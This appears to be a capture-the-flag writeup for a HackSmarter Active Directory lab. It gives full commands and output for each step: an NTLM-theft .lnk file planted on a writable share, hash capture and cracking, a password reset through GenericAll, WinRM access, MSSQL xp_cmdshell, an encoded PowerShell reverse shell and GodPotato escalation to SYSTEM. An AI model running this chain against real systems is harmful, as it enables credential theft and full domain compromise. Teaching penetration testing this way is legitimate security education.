---
title: "HackSmarter: ShareThePainAD"
description: Full writeup for ShareThePainAD on HackSmarter
date: 2026-12-09
tags:
  - hacksmarter
  - AD
image: /assets/img/posts/sharepain/cover.png
difficulty: Medium
categories:
  - Writeups
  - HackSmarter
  - AD Exploitation
author: tr3m0x
permalink: /blog/writeups/hsm/sharepain/
published: true
---


## Scenario
ShareThePainAD is a single-machine Active Directory lab on HackSmarter. The target is a Windows Server 2022 Domain Controller with a misconfigured SMB share that allows unauthenticated write access. The objective is to leverage this initial weakness to steal credentials, move laterally through the domain, and escalate privileges to SYSTEM on the DC.

## Objectives and Scope

**Objective:** You're a penetration tester on the Hack Smarter Red Team. Your mission is to infiltrate and seize control of the client's entire Active Directory environment. This isn't just a test; it's a full-scale assault to expose and exploit every vulnerability.

**Initial Access:** For this engagement, you've been granted direct access to the internal network but no credentials.

**Execution:** Your objective is simple but demanding: enumerate, exploit, and own. Your ultimate goal is not just to get in, but to achieve a full compromise, elevating your privileges until you hold the keys to the entire domain.


## Reconnaissance

### Port Scan

I started with a full TCP port scan of the target.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ sudo rustscan -b 500 -a 10.1.177.115 -- -Pn -oN dc.scan
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
TreadStone was here 🚀

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] File limit higher than batch size. Can increase speed by increasing batch size '-b 924'.
Open 10.1.177.115:53
Open 10.1.177.115:88
Open 10.1.177.115:135
Open 10.1.177.115:139
Open 10.1.177.115:389
Open 10.1.177.115:445
Open 10.1.177.115:464
Open 10.1.177.115:593
Open 10.1.177.115:636
Open 10.1.177.115:3268
Open 10.1.177.115:3269
Open 10.1.177.115:3389
Open 10.1.177.115:5985
Open 10.1.177.115:9389
Open 10.1.177.115:47001
Open 10.1.177.115:49664
Open 10.1.177.115:49665
Open 10.1.177.115:49666
Open 10.1.177.115:49667
Open 10.1.177.115:49669
Open 10.1.177.115:49672
Open 10.1.177.115:49677
Open 10.1.177.115:49676
Open 10.1.177.115:49675
Open 10.1.177.115:49721
Open 10.1.177.115:49741
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -Pn -oN dc.scan" on ip 10.1.177.115
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-09 10:16 +0000
mass_dns: Using DNS server 127.0.0.53
mass_dns: Using DNS server 192.168.115.200
mass_dns: Using DNS server 192.168.115.201
mass_dns: Using DNS server 8.8.8.8
Initiating Parallel DNS resolution of 1 host. at 10:16
mass_dns: 0.00s 1/1 [#: 4, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 10:16, 0.50s elapsed
Initiating SYN Stealth Scan at 10:16
Scanning 10.1.177.115 [26 ports]
Discovered open port 53/tcp on 10.1.177.115
Discovered open port 139/tcp on 10.1.177.115
Discovered open port 3268/tcp on 10.1.177.115
Discovered open port 445/tcp on 10.1.177.115
Discovered open port 135/tcp on 10.1.177.115
Discovered open port 49675/tcp on 10.1.177.115
Discovered open port 3389/tcp on 10.1.177.115
Discovered open port 49741/tcp on 10.1.177.115
Discovered open port 49677/tcp on 10.1.177.115
Discovered open port 49666/tcp on 10.1.177.115
Discovered open port 9389/tcp on 10.1.177.115
Discovered open port 49664/tcp on 10.1.177.115
Discovered open port 47001/tcp on 10.1.177.115
Discovered open port 49667/tcp on 10.1.177.115
Discovered open port 49676/tcp on 10.1.177.115
Discovered open port 88/tcp on 10.1.177.115
Discovered open port 636/tcp on 10.1.177.115
Discovered open port 5985/tcp on 10.1.177.115
Discovered open port 49665/tcp on 10.1.177.115
Discovered open port 49721/tcp on 10.1.177.115
Discovered open port 3269/tcp on 10.1.177.115
Discovered open port 389/tcp on 10.1.177.115
Discovered open port 464/tcp on 10.1.177.115
Discovered open port 49669/tcp on 10.1.177.115
Discovered open port 49672/tcp on 10.1.177.115
Discovered open port 593/tcp on 10.1.177.115
Completed SYN Stealth Scan at 10:16, 0.23s elapsed (26 total ports)
Nmap scan report for 10.1.177.115
Host is up, received user-set (0.10s latency).
Scanned at 2026-12-09 10:16:35 UTC for 0s

PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 126
88/tcp    open  kerberos-sec     syn-ack ttl 126
135/tcp   open  msrpc            syn-ack ttl 126
139/tcp   open  netbios-ssn      syn-ack ttl 126
389/tcp   open  ldap             syn-ack ttl 126
445/tcp   open  microsoft-ds     syn-ack ttl 126
464/tcp   open  kpasswd5         syn-ack ttl 126
593/tcp   open  http-rpc-epmap   syn-ack ttl 126
636/tcp   open  ldapssl          syn-ack ttl 126
3268/tcp  open  globalcatLDAP    syn-ack ttl 126
3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
3389/tcp  open  ms-wbt-server    syn-ack ttl 126
5985/tcp  open  wsman            syn-ack ttl 126
9389/tcp  open  adws             syn-ack ttl 126
47001/tcp open  winrm            syn-ack ttl 126
49664/tcp open  unknown          syn-ack ttl 126
49665/tcp open  unknown          syn-ack ttl 126
49666/tcp open  unknown          syn-ack ttl 126
49667/tcp open  unknown          syn-ack ttl 126
49669/tcp open  unknown          syn-ack ttl 126
49672/tcp open  unknown          syn-ack ttl 126
49675/tcp open  unknown          syn-ack ttl 126
49676/tcp open  unknown          syn-ack ttl 126
49677/tcp open  unknown          syn-ack ttl 126
49721/tcp open  unknown          syn-ack ttl 126
49741/tcp open  unknown          syn-ack ttl 126

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 0.76 seconds
           Raw packets sent: 26 (1.144KB) | Rcvd: 26 (1.144KB)
```

The open ports are consistent with a Domain Controller: DNS (53), Kerberos (88), LDAP (389/636), SMB (445), RDP (3389), and notably WinRM (5985/47001) which could allow remote shell access with valid credentials.


## Initial Access - NTLM Theft

### SMB Enumeration

With no credentials, I tested the Guest account for SMB access. The Guest account was enabled and revealed a non-default `Share` with both READ and WRITE permissions.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ nxc smb 10.1.177.115 -u guest -p '' --shares
SMB         10.1.177.115    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hack.smarter) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.177.115    445    DC01             [+] hack.smarter\guest:
SMB         10.1.177.115    445    DC01             [*] Enumerated shares
SMB         10.1.177.115    445    DC01             Share           Permissions            Remark
SMB         10.1.177.115    445    DC01             -----           -----------            ------
SMB         10.1.177.115    445    DC01             ADMIN$                                 Remote Admin
SMB         10.1.177.115    445    DC01             C$                                     Default share
SMB         10.1.177.115    445    DC01             IPC$            READ                   Remote IPC
SMB         10.1.177.115    445    DC01             NETLOGON                               Logon server share
SMB         10.1.177.115    445    DC01             Share           READ,WRITE
SMB         10.1.177.115    445    DC01             SYSVOL                                 Logon server share
```

A writable share is a classic opportunity for NTLM hash theft. If a user browses the share, a malicious `.lnk` file can force their machine to authenticate back to an attacker-controlled SMB server, leaking their NTLMv2 hash.

### Planting the Malicious File

I generated a malicious `.lnk` shortcut using `ntlm_theft` that points to my attacker IP, then uploaded it to the writable share.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ /opt/ntlm_theft/ntlm_theft.py -g lnk -s 10.200.137.144 -f 'openme'
Created: openme/openme.lnk (BROWSE TO FOLDER)
Generation Complete.
```
```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ impacket-smbclient 'guest:'@10.1.177.115
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Password:
Type help for list of commands
# shares
Share Name                Type            Comment
----------------------------------------------------------------------
ADMIN$                    DISK (SPECIAL)  Remote Admin
C$                        DISK (SPECIAL)  Default share
IPC$                      IPC (SPECIAL)   Remote IPC
NETLOGON                  DISK            Logon server share
Share                     DISK
SYSVOL                    DISK            Logon server share
# use Share
# put openme/openme.lnk
```

### Catching the Hash

I started Responder to listen for incoming NTLM authentication attempts. Shortly after, a domain user browsed the share and triggered the `.lnk` file, leaking their NTLMv2 hash.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ sudo responder -I tun0 -wv
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

           ...

[SMB] NTLMv2-SSP Client   : 10.1.177.115
[SMB] NTLMv2-SSP Username : HACK\bob.ross
[SMB] NTLMv2-SSP Hash     : bob.ross::HACK:46621acb8a1d202f:A60F6D82...000000
```

### Cracking the Hash

I cracked the captured NTLMv2 hash offline with hashcat and the `rockyou.txt` wordlist. The password was recovered almost instantly.

```zsh
hashcat 'bob.ross::HACK:46621acb8a1d202f:A60F6D82...000000' Security/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

...

5600 | NetNTLMv2 | Network Protocol

BOB.ROSS::HACK:...:...:...:[REDACTED]

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: BOB.ROSS::HACK:...
Time.Started.....: Wed Dec  9 11:29:48 2026 (0 secs)
Time.Estimated...: Wed Dec  9 11:29:48 2026 (0 secs)

Started: Wed Dec  9 11:29:47 2026
Stopped: Wed Dec  9 11:29:49 2026
```


## Active Directory Enumeration

### Kerberoasting

With `bob.ross`'s credentials, I checked for Kerberoastable accounts but found none.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ nxc ldap 10.1.177.115 -u bob.ross -p '[REDACTED]' --kerberoasting hashes.txt
LDAP        10.1.177.115    389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hack.smarter) (signing:None) (channel binding:No TLS cert)
LDAP        10.1.177.115    389    DC01             [+] hack.smarter\bob.ross:[REDACTED]
LDAP        10.1.177.115    389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.1.177.115    389    DC01             [*] Total of records returned 0
```

### User Enumeration

I enumerated domain users via LDAP. The domain had six users: `Administrator`, `Guest`, `krbtgt`, `bob.ross`, `alice.wonderland`, and `tyler.ramsey`.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ nxc ldap 10.1.177.115 -u bob.ross -p '[REDACTED]' --users-export users.txt
LDAP        10.1.177.115    389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hack.smarter) (signing:None) (channel binding:No TLS cert)
LDAP        10.1.177.115    389    DC01             [+] hack.smarter\bob.ross:[REDACTED]
LDAP        10.1.177.115    389    DC01             [*] Enumerated 6 domain users: hack.smarter
LDAP        10.1.177.115    389    DC01             -Username-                    -Last PW Set-       -BadPW-  -Description-
LDAP        10.1.177.115    389    DC01             Administrator                 2025-10-29 22:19:03 0        Built-in account for administering the computer/domain
LDAP        10.1.177.115    389    DC01             Guest                         <never>             0        Built-in account for guest access to the computer/domain
LDAP        10.1.177.115    389    DC01             krbtgt                        2025-09-03 01:23:39 0        Key Distribution Center Service Account
LDAP        10.1.177.115    389    DC01             bob.ross                      2025-10-29 22:21:23 0
LDAP        10.1.177.115    389    DC01             alice.wonderland              2025-10-29 22:23:01 0
LDAP        10.1.177.115    389    DC01             tyler.ramsey                  2025-09-03 20:55:26 1
LDAP        10.1.177.115    389    DC01             [*] Writing 6 local users to users.txt
```

### AS-REP Roasting

I tested all users for AS-REP roasting but none had Kerberos pre-authentication disabled.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ impacket-GetNPUsers hack.smarter/ -usersfile users.txt -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Guest doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User bob.ross doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User alice.wonderland doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User tyler.ramsey doesn't have UF_DONT_REQUIRE_PREAUTH set
```

### Password Reuse

I tested the recovered password against all domain accounts but it only worked for `bob.ross` — no password reuse.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ nxc ldap 10.1.177.115 -u users.txt -p '[REDACTED]' --continue-on-success
LDAP        10.1.177.115    389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hack.smarter) (signing:None) (channel binding:No TLS cert)
LDAP        10.1.177.115    389    DC01             [-] hack.smarter\Administrator:[REDACTED]
LDAP        10.1.177.115    389    DC01             [-] hack.smarter\Guest:[REDACTED]
LDAP        10.1.177.115    389    DC01             [-] hack.smarter\krbtgt:[REDACTED]
LDAP        10.1.177.115    389    DC01             [+] hack.smarter\bob.ross:[REDACTED]
LDAP        10.1.177.115    389    DC01             [-] hack.smarter\alice.wonderland:[REDACTED]
LDAP        10.1.177.115    389    DC01             [-] hack.smarter\tyler.ramsey:[REDACTED]
```


### BloodHound Collection

I collected domain data with RustHound-CE to identify attack paths in BloodHound.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ rusthound-ce -i 10.1.177.115 -u 'bob.ross' -p '[REDACTED]' -c All -z --domain hack.smarter -f dc01.hack.smarter
---------------------------------------------------
Initializing RustHound-CE at 10:40:05 on 12/09/26
Version 2.5.53 powered by @g0h4n_0
---------------------------------------------------

[2026-12-09T10:40:05Z INFO  rusthound_ce::args] Verbosity level: Info
[2026-12-09T10:40:05Z INFO  rusthound_ce::args] Collection method: All
[2026-12-09T10:40:05Z INFO  rusthound_ce::args] Domain: "hack.smarter"
[2026-12-09T10:40:05Z INFO  rusthound_ce::args] Username: Some("bob.ross")
[2026-12-09T10:40:05Z INFO  rusthound_ce::args] Output path: "./"
[2026-12-09T10:40:05Z INFO  rusthound_ce::args] Transport: Ldap
[2026-12-09T10:40:06Z INFO  rusthound_ce::transport::ldap] Connected to HACK.SMARTER Active Directory on LDAP!
[2026-12-09T10:40:06Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-09T10:40:09Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Schema,CN=Configuration,DC=hack,DC=smarter
[2026-12-09T10:40:09Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-09T10:40:09Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=hack,DC=smarter
[2026-12-09T10:40:09Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-09T10:40:09Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=DomainDnsZones,DC=hack,DC=smarter
[2026-12-09T10:40:09Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-09T10:40:09Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=ForestDnsZones,DC=hack,DC=smarter
[2026-12-09T10:40:09Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-09T10:40:10Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Configuration,DC=hack,DC=smarter
[2026-12-09T10:40:10Z INFO  rusthound_ce::api] Starting the Active Directory objects parsing...
⢀ Parsing Active Directory objects: 45%                                                                                                         [2026-12-09T10:40:10Z INFO  rusthound_ce::objects::domain] MachineAccountQuota: 10
[2026-12-09T10:40:10Z INFO  rusthound_ce::api] Parsing Active Directory objects finished!
[2026-12-09T10:40:10Z INFO  rusthound_ce::json::checker] Starting checker to replace some values...
[2026-12-09T10:40:10Z INFO  rusthound_ce::json::checker] Checking and replacing some values finished!
[2026-12-09T10:40:10Z INFO  rusthound_ce::modules::session] [sessions] 1 active target(s) after expiry/enabled filter
[2026-12-09T10:40:12Z WARN  rusthound_ce::modules::session] [DC01.HACK.SMARTER] SRVSVC rc=5 ACCESS_DENIED (hardened / non-admin)
[2026-12-09T10:40:12Z WARN  rusthound_ce::modules::session] [DC01.HACK.SMARTER] WKSSVC rc=5 (local admin required)
[2026-12-09T10:40:12Z WARN  rusthound_ce::modules::session] DC01.HACK.SMARTER WINREG: protocol: open \winreg: SMB2 status 0xc00000ac for command 0x0005 (RemoteRegistry stopped?)
[2026-12-09T10:40:12Z INFO  rusthound_ce::modules::session] [sessions] 0 session(s) enumerated in total across 1 host(s)
[2026-12-09T10:40:14Z INFO  rusthound_ce::modules::gpo::sysvol] [gpo] collected directives from 1 GPO(s) on dc01.hack.smarter SYSVOL
[2026-12-09T10:40:14Z INFO  rusthound_ce::modules] [gpo] mapping 1 GPO(s) to GPOChanges / UserRights
[2026-12-09T10:40:14Z INFO  rusthound_ce::modules::localgroup] [localgroups] 1 active target(s) after expiry/enabled filter
[2026-12-09T10:40:15Z WARN  rusthound_ce::modules::localgroup] DC01.HACK.SMARTER: 445/tcp unreachable
[2026-12-09T10:40:15Z INFO  rusthound_ce::modules::localgroup] [localgroups] 0 edge(s) across 1 host(s)
[2026-12-09T10:40:15Z INFO  rusthound_ce::modules::webclient] [webclient] 1 active target(s) after expiry/enabled filter
[2026-12-09T10:40:15Z INFO  rusthound_ce::modules::webclient] [webclient] WebClient running on 0/1 probed host(s)
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 7 users parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 61 groups parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 1 computers parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 1 ous parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 1 domains parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 2 gpos parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 75 containers parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 1 sites parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] 1 siteservers parsed!
[2026-12-09T10:40:15Z INFO  rusthound_ce::json::maker::common] .//20261209104015_hack-smarter_rusthound-ce.zip created!

RustHound-CE Enumeration Completed at 10:40:15 on 12/09/26! Happy Graphing!
```

The BloodHound graph revealed a clear attack path: `bob.ross` had **Owns**, **GenericAll**, and **WriteOwner** permissions over `alice.wonderland`, who in turn was a member of the **Remote Management Users** group. The `GenericAll` permission allows a full password reset on the target account.

![bh1](/assets/img/posts/sharepain/bh1png.png)


## Shell as alice.wonderland

### Password Reset via GenericAll

Since `bob.ross` had `GenericAll` over `alice.wonderland`, I used bloodyAD to reset her password without needing to know the current one.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ bloodyAD -H hack.smarter -u 'bob.ross' -p '[REDACTED]' set password ALICE.WONDERLAND Password123
[+] Password changed successfully!
```

### WinRM Access

With `alice.wonderland`'s new password and her membership in Remote Management Users, I connected to the DC via WinRM.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ evil-winrm-py -i 10.1.177.115 -u 'ALICE.WONDERLAND' -p 'Password123'
          _ _            _
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to '10.1.177.115:5985' as 'ALICE.WONDERLAND'
evil-winrm-py PS C:\Users\alice.wonderland\Documents>
```

```zsh
evil-winrm-py PS C:\Users\alice.wonderland> tree /f /a
Folder PATH listing
Volume serial number is 70F9-CC7D
C:.
+---.ssh
+---Desktop
|       user.txt
|
+---Documents
+---Downloads
+---Favorites
+---Links
+---Music
+---Pictures
+---Saved Games
\---Videos
evil-winrm-py PS C:\Users\alice.wonderland> type Desktop/user.txt
[REDACTED]
```

## Privilege Escalation - MSSQL + GodPotato

### Internal Service Discovery

I enumerated listening ports from the WinRM session and discovered a MSSQL instance (SQL Server Express) bound to `127.0.0.1:1433` — only accessible locally.

```zsh
evil-winrm-py PS C:\Users\alice.wonderland> netstat -ano | findstr LISTEN
  TCP    0.0.0.0:88             0.0.0.0:0              LISTENING       696
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       952
  TCP    0.0.0.0:389            0.0.0.0:0              LISTENING       696
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:464            0.0.0.0:0              LISTENING       696
  TCP    0.0.0.0:593            0.0.0.0:0              LISTENING       952
  TCP    0.0.0.0:636            0.0.0.0:0              LISTENING       696
  TCP    0.0.0.0:3268           0.0.0.0:0              LISTENING       696
  TCP    0.0.0.0:3269           0.0.0.0:0              LISTENING       696
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       828
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:9389           0.0.0.0:0              LISTENING       3212
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  ...
  TCP    127.0.0.1:1433         0.0.0.0:0              LISTENING       4464
  ...
```

### Port Forwarding with Ligolo-ng

Since MSSQL was only listening on localhost, I used Ligolo-ng to create a tunnel from my attack machine through `alice.wonderland`'s session.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ sudo ligolo-proxy -selfcert
INFO[0000] Loading configuration file ligolo-ng.yaml
WARN[0000] daemon configuration file not found. Creating a new one...
? Enable Ligolo-ng WebUI? No
WARN[0000] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC!
ERRO[0000] Certificate cache error: acme/autocert: certificate cache miss, returning a new certificate
INFO[0000] Listening on 0.0.0.0:11601
    __    _             __
   / /   (_)___ _____  / /___        ____  ____ _
  / /   / / __ `/ __ \/ / __ \______/ __ \/ __ `/
 / /___/ / /_/ / /_/ / / /_/ /_____/ / / / /_/ /
/_____/_/\__, /\____/_/\____/     /_/ /_/\__, /
        /____/                          /____/

  Made in France ♥            by @Nicocha30!
  Version: dev

ligolo-ng » INFO[0190] Agent joined.                                 id=12ffcb301d23 name="HACK\\alice.wonderland@DC01" remote="10.1.177.115:50962"
ligolo-ng »
ligolo-ng » interface_create --name ligolo
INFO[0203] Creating a new ligolo interface...
INFO[0203] Interface created!
ligolo-ng » route_add --name ligolo --route 240.0.0.1/32
INFO[0254] Route created.
ligolo-ng » session
? Specify a session : 1 - HACK\alice.wonderland@DC01 - 10.1.177.115:50962 - 12ffcb301d23
[Agent : HACK\alice.wonderland@DC01] » start --tun ligolo
INFO[0264] Starting tunnel to HACK\alice.wonderland@DC01 (12ffcb301d23)
[Agent : HACK\alice.wonderland@DC01] »
```

I verified the tunnel was working by testing connectivity to the MSSQL port.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ nc -vz 240.0.0.1 1433
240.0.0.1: inverse host lookup failed: Unknown host
(UNKNOWN) [240.0.0.1] 1433 (ms-sql-s) open
```

### MSSQL - Sysadmin Access

I connected to the MSSQL instance using `alice.wonderland`'s credentials with Windows authentication. The account had **sysadmin** privileges on the SQL Server.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/ShareThePainAD]
└─$ impacket-mssqlclient hack.smarter/ALICE.WONDERLAND:Password123@240.0.0.1 -windows-auth
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(DC01\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (HACK\alice.wonderland  dbo@master)> SELECT SYSTEM_USER, USER_NAME(), IS_SRVROLEMEMBER('sysadmin');

-   -   -
1   1   1
```

### Command Execution via xp_cmdshell

With sysadmin access, I enabled `xp_cmdshell` to execute OS commands. The SQL Server service account had `SeImpersonatePrivilege` — a classic potato attack vector.

```zsh
SQL (HACK\alice.wonderland  dbo@master)> EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
INFO(DC01\SQLEXPRESS): Line 185: Configuration option 'show advanced options' changed from 1 to 1. Run the RECONFIGURE statement to install.
INFO(DC01\SQLEXPRESS): Line 185: Configuration option 'xp_cmdshell' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL (HACK\alice.wonderland  dbo@master)> xp_cmdshell "whoami /priv"
output
--------------------------------------------------------------------------------
NULL
PRIVILEGES INFORMATION
----------------------
NULL
Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeMachineAccountPrivilege     Add workstations to domain                Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
NULL
```

### Reverse Shell from MSSQL

I used `xp_cmdshell` to execute a PowerShell reverse shell payload and caught the connection with Penelope.

```zsh
SQL (HACK\alice.wonderland  dbo@master)> xp_cmdshell "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0..."
```

### GodPotato - Escalation to SYSTEM

With `SeImpersonatePrivilege` available, I uploaded GodPotato to the target and used it to execute commands as `NT AUTHORITY\SYSTEM`.

```zsh
(Penelope)─(Session [1])> upload /home/tr3m0x/Security/HackTheBox/PingPong/GodPotato-NET4.exe
[+] Uploaded "C:\ProgramData\GodPotato-NET4.exe"
```

```zsh
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd "cmd /c whoami"
[*] CombaseModule: 0x140704377077760
[*] DispatchTable: 0x140704379668344
[*] UseProtseqFunction: 0x140704378960688
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\f6299a17-0041-46bf-a341-79b26a30a505\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00009002-0bd0-ffff-9646-1b7dd3b77566
[*] DCOM obj OXID: 0x961ec4abdfbd3907
[*] DCOM obj OID: 0x1c9ed1d2c4427f15
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 952 Token:0x736  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 2956
nt authority\system
```

I grabbed the root flag as SYSTEM.

```zsh
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"
...
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 2992
[REDACTED]
```


And that's it for ShareThePainAD!
